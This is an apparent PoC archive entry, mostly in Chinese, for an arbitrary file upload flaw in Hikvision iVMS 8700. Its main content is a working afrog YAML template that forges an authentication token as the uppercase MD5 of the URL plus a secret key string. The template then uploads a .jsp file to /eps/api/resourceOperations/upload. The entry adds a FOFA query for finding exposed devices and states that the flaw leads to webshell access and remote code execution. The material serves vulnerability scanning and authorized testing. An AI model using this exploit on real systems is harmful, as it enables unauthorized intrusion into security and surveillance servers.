---
title: 'hikvision-ivms-8700-fileupload: 海康威视 IVMS 8700 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: hikvision ivms 8700
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-ivms-8700-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/uZotqTQCnzybKVKesF4H0ylWJmMF3U-FbSMMnd6WWKbLZpPsAD9p3epaVR-bafHJ2aS2EEnXcYifo6hhiOsMgf6P5kCZBaj3BNL09tH3phC1tFKEW8wpisFPp_ifl12UEiM
references:
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%B7%A2%E5%AE%89%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-7-14-%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86iVMS%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://blog.csdn.net/2301_76223496/article/details/137763163
- https://cn-sec.com/archives/2359051.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://developer.aliyun.com/article/1334065
- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
- https://buaq.net/go-205132.html
- https://zhuanlan.zhihu.com/p/639514473
---

# hikvision-ivms-8700-fileupload: 海康威视 IVMS 8700 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uZotqTQCnzybKVKesF4H0ylWJmMF3U-FbSMMnd6WWKbLZpPsAD9p3epaVR-bafHJ2aS2EEnXcYifo6hhiOsMgf6P5kCZBaj3BNL09tH3phC1tFKEW8wpisFPp_ifl12UEiM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision ivms 8700
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hikvision iVMS integrated security system has a vulnerability that allows arbitrary file uploads. Attackers can exploit this vulnerability by obtaining the encryption key to create a forged token. By using the forged token, they can make requests to the "/resourceOperations/upload" interface to upload files of their choice. This can lead to gaining unauthorized webshell access on the server, enabling remote execution of malicious code.fofa: icon_hash="-911494769"

## PoC

```yaml
id: hikvision-ivms-8700-fileupload

info:
  name: 海康威视 IVMS 8700 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Hikvision iVMS integrated security system has a vulnerability that allows arbitrary file uploads. Attackers can exploit this vulnerability by obtaining the encryption key to create a forged token. By using the forged token, they can make requests to the "/resourceOperations/upload" interface to upload files of their choice. This can lead to gaining unauthorized webshell access on the server, enabling remote execution of malicious code.
    fofa: icon_hash="-911494769"
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/130807691
    - https://github.com/sccmdaveli/hikvision-poc/blob/main/ivms-poc.py
    - https://mp.weixin.qq.com/s/khra2Z6U57kktxGooUEu-A
  tags: hikvision,ivms8700,fileupload
  created: 2024/01/06

set:
  url: request.url.scheme+"://"+request.url.host+"/eps/api/resourceOperations/uploadsecretKeyIbuilding"
  token: toUpper(md5(url))
  rboundary: randomLowercase(8)
  randstr: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /eps/api/resourceOperations/upload?token={{token}}
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"fileUploader\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randstr}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"success":true') && response.body.bcontains(b'"resourceName":')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-ivms-8700-fileupload-海康威视-ivms-8700-任意文件上传.yaml`](../../pocs/2025/2025_hikvision-ivms-8700-fileupload-海康威视-ivms-8700-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-ivms-8700-fileupload.yaml
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%B7%A2%E5%AE%89%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-7-14-%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86iVMS%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.hikvision.com/cn/support/CybersecurityCenter/SecurityNotices/2023-03/
- https://blog.csdn.net/2301_76223496/article/details/137763163
- https://cn-sec.com/archives/2359051.html
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://developer.aliyun.com/article/1334065
- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
- https://buaq.net/go-205132.html
- https://zhuanlan.zhihu.com/p/639514473
